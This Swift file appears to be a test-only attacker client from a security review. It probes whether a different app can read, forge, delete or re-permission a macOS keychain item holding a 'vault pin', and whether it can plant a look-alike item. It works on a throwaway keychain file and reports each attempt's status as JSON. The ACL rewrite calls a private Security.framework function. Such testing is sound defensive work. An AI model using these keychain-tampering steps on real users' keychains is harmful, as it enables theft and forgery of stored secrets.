// TEST-ONLY attacker client for the vault pin (security review F-4 / C2). A DIFFERENT code identity from
// sa-vault-pin-helper, running as the same user. User interaction is disabled before anything else, so it can
// never show a prompt: anything that would need one fails with errSecInteractionNotAllowed (-25308).
// It only ever touches the throwaway keychain FILE named on its command line (never the search list).
//   pin-attacker <keychain-path> <account> [password-or-empty]
// Prints one JSON object: the OSStatus of every attempt.
import Foundation
import Security

SecKeychainSetUserInteractionAllowed(false)
let a = CommandLine.arguments
guard a.count >= 3 else { print("{\"error\":\"usage\"}"); exit(2) }
let path = a[1], account = a[2], pw = a.count > 3 ? a[3] : ""
let SERVICE = "com.scripture-armor.vault-pin"
var out: [String: Any] = [:]
func rec(_ k: String, _ st: OSStatus) { out[k] = ["osstatus": Int(st), "text": (SecCopyErrorMessageString(st, nil) as String?) ?? ""] }

var kc: SecKeychain?
rec("open", SecKeychainOpen(path, &kc))
if !pw.isEmpty { rec("unlock_with_password", SecKeychainUnlock(kc, UInt32(pw.utf8.count), pw, true)) }
let base: [String: Any] = [kSecClass as String: kSecClassGenericPassword, kSecAttrService as String: SERVICE, kSecAttrAccount as String: account,
                           kSecMatchSearchList as String: [kc!] as CFArray]

// 1. metadata (attributes, no secret)
do { var q = base; q[kSecReturnAttributes as String] = true; var r: CFTypeRef?; rec("read_attributes", SecItemCopyMatching(q as CFDictionary, &r)) }
// 2. read the pin bytes
do {
    var q = base; q[kSecReturnData as String] = true; var r: CFTypeRef?
    let st = SecItemCopyMatching(q as CFDictionary, &r); rec("read_data", st)
    if st == errSecSuccess { out["read_data_bytes"] = (r as? Data)?.count ?? 0 }
}
// 3. modify the pin bytes
rec("update_data", SecItemUpdate(base as CFDictionary, [kSecValueData as String: Data("{\"forged\":true}".utf8)] as CFDictionary))
// 4. delete the pin item
rec("delete_item", SecItemDelete(base as CFDictionary))
// 5. rewrite the item ACL so that the attacker is trusted (without the keychain password)
var itemRef: CFTypeRef?
do { var q = base; q[kSecReturnRef as String] = true; rec("find_item_ref", SecItemCopyMatching(q as CFDictionary, &itemRef)) }
if let item = itemRef {
    var acc: SecAccess?
    rec("copy_item_access", SecKeychainItemCopyAccess(item as! SecKeychainItem, &acc))
    if let acc = acc {
        var acls: CFArray?; SecAccessCopyACLList(acc, &acls)
        var dump: [[String: Any]] = []
        for acl in (acls as? [SecACL]) ?? [] {
            var apps: CFArray?; var desc: CFString?; var sel = SecKeychainPromptSelector()
            SecACLCopyContents(acl, &apps, &desc, &sel)
            dump.append(["authorizations": (SecACLCopyAuthorizations(acl) as? [String]) ?? [], "trusted_apps": apps == nil ? "ANY" : "\((apps as? [Any])?.count ?? 0) app(s)", "prompt_selector": sel.rawValue])
        }
        out["item_acl"] = dump
    }
    var me: SecTrustedApplication?; SecTrustedApplicationCreateFromPath(nil, &me)
    var mine: SecAccess?; SecAccessCreate("attacker" as CFString, [me!] as CFArray, &mine)
    rec("set_item_access_without_password", SecKeychainItemSetAccess(item as! SecKeychainItem, mine!))
    if !pw.isEmpty {
        // the keychain password lets a caller rewrite an item's ACL without a prompt (legacy keychain API)
        // not in the public headers; exported by Security.framework (what `security set-generic-password-partition-list` uses)
        typealias SetWithPw = @convention(c) (SecKeychainItem, SecAccess, UInt32, UnsafeRawPointer) -> OSStatus
        if let sym = dlsym(dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW), "SecKeychainItemSetAccessWithPassword") {
            let f = unsafeBitCast(sym, to: SetWithPw.self)
            let st = pw.withCString { f(item as! SecKeychainItem, mine!, UInt32(pw.utf8.count), UnsafeRawPointer($0)) }
            rec("set_item_access_with_keychain_password", st)
        } else { out["set_item_access_with_keychain_password"] = "symbol-not-found" }
        var q = base; q[kSecReturnData as String] = true; var r: CFTypeRef?
        let st = SecItemCopyMatching(q as CFDictionary, &r); rec("read_data_after_acl_rewrite", st)
        if st == errSecSuccess { out["read_data_after_acl_rewrite_bytes"] = (r as? Data)?.count ?? 0 }
    }
}
// 6. plant a look-alike item (same service/account) next to the real one
do {
    let q: [String: Any] = [kSecClass as String: kSecClassGenericPassword, kSecAttrService as String: SERVICE, kSecAttrAccount as String: account,
                            kSecValueData as String: Data("{}".utf8), kSecUseKeychain as String: kc!]
    rec("add_lookalike_item", SecItemAdd(q as CFDictionary, nil))
}
let d = try! JSONSerialization.data(withJSONObject: out, options: [.sortedKeys])
print(String(data: d, encoding: .utf8)!)
